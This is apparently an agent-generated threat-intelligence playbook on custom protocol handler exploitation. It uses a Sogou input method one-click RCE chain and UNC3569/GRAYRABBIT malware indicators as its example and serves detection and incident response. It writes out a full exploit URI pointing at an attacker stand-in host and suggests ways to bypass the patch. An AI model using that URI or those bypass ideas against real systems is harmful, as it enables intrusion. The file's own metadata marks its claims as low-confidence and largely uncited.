---
agent: threat
version: 1
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 1
claims: 81
single_source_claims: 26
uncited_claims: 55
confidence: low
from_proposal: 20261118-151400.json
---

# Custom protocol handler exploitation leading to RCE

## When it applies
- Desktop application security assessments, especially Chinese/East Asian software (IME, messaging, browsers, media players).
- Incident response where initial access came from a single-click link with unusual URI scheme (custom://).
- Investigations of zero-click or one-click RCE chains in widely deployed applications.
- Exploitation chains involving embedded browser engines (CEF, Electron, WebView2) within desktop applications.

## Triage signals
- Process trees showing custom protocol handler binaries (e.g., biz_helper.exe, launcher.exe, handler.exe) spawning application components with unusual command-line arguments. [a44134da0f07029e]
- Command lines containing custom URL schemes (sgbiz:, appname:, protocol:) with parameters like -url=, -page=, -module=, -param=. [a44134da0f07029e]
- Embedded browser processes (CEF, Chromium, WebView) spawned by non-browser applications, especially when navigating to external domains. [a44134da0f07029e]
- Applications containing ancient embedded browser engines (Chromium <90, CEF <90) with disabled sandboxing or security features. [a44134da0f07029e]
- Download-and-sideload patterns: application writes files to temp directories, then executes them with CREATE_NO_WINDOW flag. [a44134da0f07029e]

## Investigation path
1. **When initial access came from a single-click link, extract and decode the full URI.** Look for custom protocol schemes (sgbiz:, appname:, etc.) and parse all parameters. URL-decode iteratively until you reach cleartext. Example: `sgbiz:sg_process?module=sgmyinput.exe&param=-page=skincenter -url=https://malicious.example/exploit.html` [a44134da0f07029e]
2. **Identify the protocol handler registration in Windows Registry.** Check `HKEY_CLASSES_ROOT\<scheme>\shell\open\command` for the handler binary path and command-line template. This tells you which process receives the URL and how parameters are passed. [a44134da0f07029e]
3. **Reverse engineer the handler binary's parameter validation logic separately for each parameter.** Do not assume that validation of one parameter (e.g., module path) implies validation of another (e.g., arguments). Look for:
   - Which parameters are passed to child processes as command-line arguments
   - Whether arguments are sanitized, quoted, or escaped before spawning
   - Forbidden character checks, path traversal prevention, file existence verification
   - Parameters that are URL-decoded then passed directly without validation
   [a44134da0f07029e]
4. **Analyze child process binaries for additional attack surface.** When the handler spawns application components, check each for:
   - Command-line parameter handlers (what flags does it accept?)
   - Embedded browser instantiation (does it create CEF, Chromium, WebView2?)
   - URL navigation logic (does it validate schemes, domains, content?)
   - File access patterns (does it load local files based on parameters?)
   [a44134da0f07029e]
5. **For embedded browser components, assess three critical configurations:**
   - **Version/CVE exposure:** Extract version from libcef.dll, chrome.dll, or binary metadata. Compare against chromiumdash.appspot.com to identify known vulnerabilities. Chromium 80 = ~60 versions outdated, exploitable by CVE-2021-38003 and many others. [a44134da0f07029e]
   - **Sandbox status:** Search binary for `CefSettings.no_sandbox` or strings like `--no-sandbox`. If no_sandbox is TRUE or hardcoded to 1, the browser runs without process isolation—RCE in renderer = RCE on host. [a44134da0f07029e]
   - **Security flags:** Grep for `disable-web-security`, `allow-file-access-from-files`, `disable-site-isolation-trials`. These flags disable same-origin policy, allow file:// access from web content, and remove cross-origin protections. [a44134da0f07029e]
6. **Reconstruct the full exploitation chain by chaining vulnerabilities.** Example chain for CVE-2026-51990:
   - **Vuln 1 (Handler):** biz_helper.exe passes param parameter unvalidated as command-line arguments to SGMyInput.exe
   - **Vuln 2 (Navigation):** SGMyInput.exe skincenter page accepts -url parameter and navigates CEF webview to it without scheme/domain validation
   - **Vuln 3 (Browser):** CEF is Chromium 80 (CVE-2021-38003), sandbox disabled, same-origin policy disabled → attacker-controlled JavaScript achieves RCE
   - **Result:** One-click RCE via `sgbiz:sg_process?module=sgmyinput.exe&param=-page=skincenter -url=https://attacker.com/exploit.html`
   [a44134da0f07029e]
7. **For observed exploitation, retrieve and analyze the exploit page.** Pull the HTML/JavaScript from the attacker's URL (if still live) or from browser cache, web proxy logs, or PCAP. Look for:
   - JavaScript obfuscation (array index shuffling, hex/unicode encoding, eval chains)
   - Known exploit patterns (CVE references, PoC code from GitHub/exploit-db)
   - Shellcode delivery (WebAssembly RWX memory, ArrayBuffer overwrites, type confusion)
   - Download URLs in shellcode (URLDownloadToFileA calls, fetch/XMLHttpRequest to C2)
   [a44134da0f07029e]
8. **Analyze the post-exploitation payload delivery.** For UNC3569/GRAYRABBIT pattern:
   - Shellcode downloads three files: legitimate binary (e.g., 7z.exe), trojanized DLL (7zp.dll renamed to 7z.dll), encrypted payload (p)
   - Executes legitimate binary with CREATE_NO_WINDOW to trigger DLL sideloading
   - Loader DLL (check exports: GetModuleProp or similar) decrypts payload with XOR, often with anti-sandbox gates (process count check)
   - Final payload is reflectively loaded PE with characteristic exports (e.g., CoreClientInstall, CoreClientStart for GRAYRABBIT)
   [a44134da0f07029e]
9. **If the vendor patches the vulnerability, binary diff the handler to understand the fix.** Compare pre-patch and post-patch versions. For CVE-2026-51990 patch:
   - Added URL-bearing switch detection (-url, -firsturl)
   - Calls InternetCrackUrlW to parse URL
   - Rejects non-HTTPS schemes
   - Extracts hostname, lowercases it, suffix-matches against allowlist (sogou.com, qq.com, woa.com)
   - **Note what wasn't fixed:** CEF configuration unchanged (still Chromium 80, no_sandbox=1, disable-web-security=1). Patch blocks external URLs but doesn't fix the underlying vulnerable browser.
   [a44134da0f07029e]
10. **Hunt for alternate entry points post-patch.** If the vendor only patches the protocol handler gate but leaves the sink (embedded browser) vulnerable, look for:
    - file:// URLs in configuration files that load into the same CEF component
    - Deeplinks from other applications that bypass the protocol handler
    - Command-line arguments to the application that directly instantiate the vulnerable browser component
    - Open redirects or SSRF on allowlisted domains that let you navigate to attacker-controlled content
    [a44134da0f07029e]
11. **Cluster exploitation infrastructure.** For UNC3569:
    - Download servers consistently use Alibaba Cloud Hong Kong/Singapore (AS45102)
    - Check for sibling open directories hosting other campaign files (7z.exe, boy.dll, p pattern)
    - PEB-walk API resolution via ROR8 hashing is a strong fingerprint
    - RC4 with short static keys (e.g., m5b1u3) in C2 protocol
    - GRAYRABBIT exports: CoreClientInstall, CoreClientStart
    - Two-stage packaging: PIC stub at offset 0xC7 + single-byte XOR PE (key 0x33 observed)
    [a44134da0f07029e]

## Detection ideas
- Alert when custom protocol handler binaries (non-browser processes) spawn child processes with command lines containing both URL parameters (-url=, -page=, etc.) and domains not matching the application vendor (e.g., SGMyInput.exe navigating to non-sogou.com domains). [a44134da0f07029e]
- Detect embedded browser processes spawned by non-browser applications making outbound network connections to non-vendor domains, especially on port 443 raw TCP (no TLS handshake). [a44134da0f07029e]
- Flag file writes to C:\Users\Public\Documents\ or temp directories followed by immediate execution with CREATE_NO_WINDOW flag, especially for common sideload hosts (7z.exe, rundll32.exe, regsvr32.exe). [a44134da0f07029e]
- Hunt for DLL sideloading self-deletion via NTFS ADS: SetFileInformationByHandle with FileRenameInfo to rename file to alternate data stream (contains colon), followed by FileDispositionInfo with DeleteFile=TRUE. [a44134da0f07029e]
- Monitor for PEB-walk API resolution patterns in process memory: call/pop + InLoadOrderModuleList traversal + ROR8 hash comparison loops. [a44134da0f07029e]

## Response checks
- Update affected applications immediately. For CVE-2026-51990, Sogou Input Method 16.3.0.3498+ contains the patch.
- If the patch only fixes the protocol handler but leaves the embedded browser vulnerable, consider blocking the application at the network edge until a complete fix is available.
- Rotate credentials and secrets on systems where exploitation occurred, especially if the payload included credential theft or lateral movement capabilities.
- For UNC3569 GRAYRABBIT infections, hunt for RC4 C2 traffic (static key m5b1u3), reflectively loaded PEs with CoreClientInstall/CoreClientStart exports, and plugin loader activity (command 5 beacon).
- Check download/staging directories (C:\Users\Public\Documents\, %TEMP%) for remnants of sideload chains even after self-deletion—MFT forensics may recover deleted files.

## Pitfalls
- Partial patches that fix the entry point (protocol handler) but not the sink (embedded browser) leave the attack surface intact. Alternate entry points (file://, local config, command-line) may still reach the vulnerable component. [a44134da0f07029e]
- Ancient embedded browsers (Chromium <90, CEF <90) are persistent attack surface in desktop applications, especially Chinese software. Do not assume desktop apps ship current browsers. [a44134da0f07029e]
- Sandbox status and security flags must all be hardened. Fixing one (e.g., patching CEF version) while leaving sandbox disabled or same-origin policy disabled still leaves RCE surface. [a44134da0f07029e]
- DLL sideloading self-deletion via NTFS ADS avoids DeleteFileW/DeleteFileA hooks and leaves minimal forensic traces. Check MFT and NTFS journal for ADS rename sequences. [a44134da0f07029e]
- UNC3569 staging infrastructure on Alibaba Cloud may use open directories that are quickly closed after discovery. Enumerate and archive immediately.
- The two-stage GRAYRABBIT payload format (PIC stub + XOR PE) with anti-sandbox gates means static analysis alone may not reveal the final payload. Dynamic analysis in a realistic environment (50+ processes) is needed.

## Open questions
- Were other Chinese desktop applications (Baidu IME, QQ, WeChat) tested for similar protocol handler argument injection vulnerabilities? [a44134da0f07029e]
- Can the Sogou allowlist (sogou.com, qq.com, woa.com) be bypassed via open redirects or SSRF on those domains? [a44134da0f07029e]
- What is the full plugin ecosystem for GRAYRABBIT command 5? The report describes the loader but not the downloaded modules. [a44134da0f07029e]
- Is RABBITFUR a distinct tool or a delivery mechanism category that includes embedded shellcode like CVE-2026-51990? [a44134da0f07029e]
- Has the RC4 key m5b1u3 remained constant since 2021 across all GRAYRABBIT samples, or does it vary by campaign? [a44134da0f07029e]
- Is Tencent planning to upgrade the embedded CEF browser in Sogou, or is Chromium 80 locked in by dependencies? [a44134da0f07029e]
- What is the evidence grade for the UNC3569/i-SOON business relationship mentioned in leaked 2024 communications? [a44134da0f07029e]

## Sources
- a44134da0f07029e-threat: https://www.gendigital.com/blog/insights/research/one-click-backdoor-sogou